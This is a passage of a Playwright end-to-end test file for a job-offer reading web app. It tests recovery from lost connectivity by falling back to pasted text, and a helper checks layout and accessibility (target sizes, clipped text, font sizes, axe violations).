  await page.getByLabel("Or paste its text").fill("Base salary: $170,000");
  await button(page, "Read this text").click();
  await expect(option(page, "Yearly salary")).toBeVisible();
  expect(scripts.filter((s) => s.name.startsWith("pdf"))).toEqual([]);
});

test("losing the connection breaks only this, and says so", async ({ page, context }) => {
  await page.goto("/");
  await context.setOffline(true);
  await button(page, WAY_IN).click();
  await expect(page.getByText("That didn’t load.")).toBeVisible();
  await context.setOffline(false);
  await page.reload();
  await button(page, WAY_IN).click();
  await expect(dialog(page)).toBeVisible();
  await context.setOffline(true);
  await choose(page, OFFER());
  await expect(trouble(page)).toContainText("The PDF reader didn’t load.");
  await page.getByLabel("Or paste its text").fill("Base salary: $170,000");
  await button(page, "Read this text").click();
  await expect(option(page, "Yearly salary")).toBeVisible();
});

/** Nothing cut off, big enough targets and text, and nothing axe can find. */
async function expectSound(page: Page) {
  const found = await dialog(page).evaluate((box) => {
    const seen = [...box.querySelectorAll("*")].filter((e) => e.checkVisibility());
    const size = (e: Element) => Number.parseFloat(getComputedStyle(e).fontSize);
    const target = (e: Element) => (e.closest("label") ?? e).getBoundingClientRect();
    return {
      sideways: box.scrollWidth - box.clientWidth,
      small: seen
        .filter((e) => e.matches("button, input, textarea"))
        .filter((e) => target(e).width < 43.9 || target(e).height < 43.9)
        .map((e) => e.outerHTML.slice(0, 80)),
      cutOff: seen
        .filter((e) => e.matches("button, h2, h3, p, q, label, li, b"))
        .filter(
          (e) => e.scrollWidth > e.clientWidth + 1 && getComputedStyle(e).display !== "inline",
        )
        .map((e) => e.textContent),
      smallText: seen.filter((e) => size(e) < (e.matches("input, textarea") ? 16 : 14)).length,
    };
  });
  expect(found).toEqual({ sideways: 0, small: [], cutOff: [], smallText: 0 });
  const { violations } = await new AxeBuilder({ page }).analyze();
  expect(violations.map((v) => `${v.id}: ${v.nodes[0]?.html}`)).toEqual([]);
}
